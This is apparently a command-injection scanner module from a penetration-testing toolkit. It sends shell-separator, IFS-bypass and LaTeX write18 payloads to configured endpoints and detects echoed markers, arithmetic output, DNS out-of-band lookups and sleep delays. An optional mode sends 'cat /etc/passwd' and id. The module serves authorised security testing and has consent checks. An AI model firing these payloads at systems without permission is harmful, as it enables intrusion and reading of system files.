#!/usr/bin/env python3
"""command_injection.py - safe canary checks for OS command injection.

Proves injection by making the server echo a unique marker, not by running a
destructive command. Time-based checks are used only as a fallback.

Config (--cmd-injection cmd.json):

{
  "confirm": true,
  "allow_payload": true,
  "allow_state_change": false,
  "direct": false,
  "baseline": "echo harness-baseline",
  "control": "echo harness-control",
  "endpoints": [
    {"method": "GET", "path": "/ping", "param": "host"},
    {"method": "POST", "path": "/api/convert", "param": "name",
     "transport": "json"}
  ],
  "latex": false
}
"""
import html
import json
import re
import secrets
import time
from typing import List
from urllib.parse import parse_qsl, urlencode, urljoin, urlparse, urlunparse

import requests

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

requests.packages.urllib3.disable_warnings()
FINDINGS = []
_SEEN = set()


def finding(severity, title, url, detail="", evidence="", request=None,
            response=None, confidence="confirmed", param=None):
    key = (title, url, param)
    if key in _SEEN:
        return None
    _SEEN.add(key)
    f = {"module": "cmd_injection", "severity": severity, "title": title,
         "url": url, "detail": detail, "evidence": (evidence or "")[:400],
         "confidence": confidence}
    if request:
        f["request"] = request
    if response:
        f["response"] = response
    FINDINGS.append(f)
    print(f"\033[1;31m[{severity}]\033[0m {title} :: {detail}", flush=True)
    return f


def _with_param(url, name, value):
    parsed = urlparse(url)
    query = dict(parse_qsl(parsed.query, keep_blank_values=True))
    query[name] = value
    return urlunparse(parsed._replace(query=urlencode(query)))


def _request(session, endpoint, base, param, value, transport):
    method = str(endpoint.get("method") or "GET").upper()
    path = str(endpoint.get("path") or "/")
    url = path if path.startswith(("http://", "https://")) else urljoin(base, path)
    headers = dict(endpoint.get("headers") or {})
    if method == "GET":
        try:
            return session.get(_with_param(url, param, value), headers=headers,
                               timeout=20, verify=False), url, method
        except requests.RequestException as exc:
            print(f"[!] cmd_injection: {type(exc).__name__} on {method} {url}",
                  flush=True)
            return None, url, method
    extra = dict(endpoint.get("body") or {})
    extra[param] = value
    try:
        if transport == "json":
            return session.request(method, url, json=extra,
                                   headers=headers, timeout=20,
                                   verify=False), url, method
        return session.request(method, url, data=extra,
                               headers=headers, timeout=20,
                               verify=False), url, method
    except requests.RequestException as exc:
        print(f"[!] cmd_injection: {type(exc).__name__} on {method} {url}",
              flush=True)
        return None, url, method


def payloads(marker, latex=False):
    quoted = "'" + "'".join(marker) + "'"
    out = [
        (f";echo {marker}", "semicolon echo"),
        (f"|echo {marker}", "pipe echo"),
        (f"&& echo {marker}", "and echo"),
        (f"|| echo {marker}", "or echo"),
        (f";echo `echo {marker}`", "backtick echo"),
        (f";echo $(echo {marker})", "dollar echo"),
        (f"\necho {marker}", "newline echo"),
        (f";printf {marker}", "semicolon printf"),
        (f";echo${{IFS}}{marker}", "IFS echo"),
        (f";echo ${{IFS}}{marker}", "parameter IFS echo"),
        (f";echo {quoted}", "quote-split echo"),
        (f";{{echo,{marker}}}", "brace expansion"),
        (f"& echo {marker}", "windows and echo"),
        (f"| echo {marker}", "windows pipe echo"),
    ]
    if latex:
        out += [
            (f'\\input{{|"echo {marker}"}}', "latex input pipe"),
            (f"\\write18{{echo {marker}}}", "latex write18"),
        ]
    return out


def derived_payloads():
    """Payloads whose expected output is not present in the request.

    This avoids the reflection false positive where an app echoes the submitted
    command (including a literal marker) without executing it.
    """
    return [
        (";echo $((7331*7))", "arithmetic echo", "51317"),
        ("|echo $((7331*7))", "arithmetic pipe", "51317"),
        (";echo `echo $((7331*7))`", "arithmetic backtick", "51317"),
        (";echo $(echo $((7331*7)))", "arithmetic substitution", "51317"),
        (";echo${IFS}$((7331*7))", "arithmetic IFS", "51317"),
        (";echo ${IFS}$((7331*7))", "arithmetic parameter IFS", "51317"),
    ]


DIRECT_COMMANDS = [
    ("id", r"uid=\d+\(", "id output"),
    ("cat /etc/passwd", r"root:x:0:0:", "passwd read"),
    ("uname -a", r"\bLinux\b", "uname output"),
]


def run(targets: List[str], cmd_injection: str = None, auth_token: str = None,
        oob_domain: str = None, oob=None):
    if not cmd_injection:
        print("[SKIP] cmd_injection: no --cmd-injection config", flush=True)
        return []
    try:
        cfg = json.load(open(cmd_injection))
    except Exception as exc:  # noqa: BLE001
        print(f"[ERROR] cmd_injection: cannot read config: {exc}", flush=True)
        return []
    if cfg.get("confirm") is not True or cfg.get("allow_payload") is not True:
        print("[REFUSE] cmd_injection: confirm and allow_payload must be true",
              flush=True)
        return []
    endpoints = cfg.get("endpoints") or []
    if not endpoints:
        print("[REFUSE] cmd_injection: endpoints list is required", flush=True)
        return []
    latex = cfg.get("latex") is True
    FINDINGS.clear()
    _SEEN.clear()

    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
    session.headers.update(cfg.get("headers") or {})
    if auth_token:
        session.headers["Authorization"] = f"Bearer {auth_token}"

    for base in targets:
        ok, why = probe_reachable(session, base)
        if not ok:
            unreachable_report(__name__, base, why)
            continue
        for endpoint in endpoints:
            method = str(endpoint.get("method") or "GET").upper()
            if method not in ("GET", "HEAD", "POST", "PUT", "PATCH"):
                continue
            if method not in ("GET", "HEAD") and cfg.get("allow_state_change") is not True:
                print(f"[skip] cmd_injection: {method} needs allow_state_change",
                      flush=True)
                continue
            param = str(endpoint.get("param") or "cmd")
            transport = str(endpoint.get("transport") or "query").lower()
            marker = "rce" + secrets.token_hex(4)
            baseline_value = str(cfg.get("baseline") or "test")
            control_value = str(cfg.get("control") or "127.0.0.1")
            baseline, url, _ = _request(session, endpoint, base, param,
                                        baseline_value, transport)
            if baseline is None:
                continue
            base_time = time.monotonic()
            base_resp, _, _ = _request(session, endpoint, base, param,
                                       control_value, transport)
            base_elapsed = time.monotonic() - base_time
            base_text = base_resp.text if base_resp is not None else ""

            for payload, label in payloads(marker, latex):
                resp, _, _ = _request(session, endpoint, base, param, payload,
                                      transport)
                if resp is None:
                    continue
                text = resp.text or ""
                norm = html.unescape(text)
                base_norm = html.unescape(base_text)
                norm_payload = html.unescape(payload)
                if marker in norm and marker not in base_norm:
                    # Suppress pure reflection, including HTML/JSON-escaped
                    # reflection. If the marker appears only inside the echoed
                    # payload, the app did not execute it.
                    reflected = norm_payload in norm
                    outside = norm.replace(norm_payload, "")
                    if reflected and marker not in outside:
                        continue
                    # Literal marker is not proof; keep it as a candidate.
                    finding(
                        "MEDIUM",
                        f"Possible OS command injection ({label})", url,
                        "literal marker present; confirm with a derived output",
                        text[:350],
                        request={"method": method, "url": url},
                        response={"status": resp.status_code,
                                  "excerpt": text[:300]},
                        confidence="candidate", param=param)
                    break

            for payload, label, expected in derived_payloads():
                resp, _, _ = _request(session, endpoint, base, param, payload,
                                      transport)
                if resp is None:
                    continue
                text = resp.text or ""
                norm = html.unescape(text)
                base_norm = html.unescape(base_text)
                if expected in norm and expected not in base_norm and \
                        expected not in payload:
                    finding(
                        "CRITICAL",
                        f"OS command injection ({label})", url,
                        "derived command output was not present in the request",
                        text[:350],
                        request={"method": method, "url": url},
                        response={"status": resp.status_code,
                                  "excerpt": text[:300]},
                        param=param)
                    break

            if oob_domain:
                token = oob.token("cmd") if oob is not None else marker
                dns_payload = f";nslookup {token}.{oob_domain}"
                _request(session, endpoint, base, param, dns_payload, transport)
                if oob is not None:
                    hit = oob.wait(token, timeout=10)
                    if hit:
                        finding(
                            "CRITICAL", "Blind command injection via DNS OOB",
                            url, f"param={param} token={token}",
                            json.dumps(hit)[:400],
                            request={"method": method, "url": url},
                            response={"status": None}, param=param)
                        break

            # Time-based fallback using the same endpoint.
            for payload in (f";sleep 5", f"|sleep 5", f"$(sleep 5)"):
                start = time.monotonic()
                resp, _, _ = _request(session, endpoint, base, param, payload,
                                      transport)
                elapsed = time.monotonic() - start
                if elapsed >= 4.5 and elapsed - base_elapsed >= 3.5:
                    finding(
                        "HIGH",
                        "Blind command injection (time-based)", url,
                        f"{payload} delayed the response by {elapsed:.1f}s "
                        f"over a {base_elapsed:.1f}s baseline",
                        getattr(resp, "text", "")[:250],
                        request={"method": method, "url": url},
                        response={"status": getattr(resp, "status_code", None)},
                        confidence="candidate", param=param)
                    break

            # Direct command execution (argument injection) for endpoints that
            # pass the parameter straight to exec/spawn without a shell.
            if cfg.get("direct") is True:
                for command, pattern, label in DIRECT_COMMANDS:
                    resp, _, _ = _request(session, endpoint, base, param,
                                          command, transport)
                    text = getattr(resp, "text", "") or ""
                    if resp is not None and re.search(pattern, text) \
                            and not re.search(pattern, base_norm):
                        finding(
                            "CRITICAL", f"OS command execution ({label})", url,
                            f"direct command output for: {command}",
                            text[:350],
                            request={"method": method, "url": url},
                            response={"status": resp.status_code,
                                      "excerpt": text[:300]}, param=param)
                        break
    return FINDINGS


if __name__ == "__main__":
    import sys
    print(run(sys.argv[1:]))
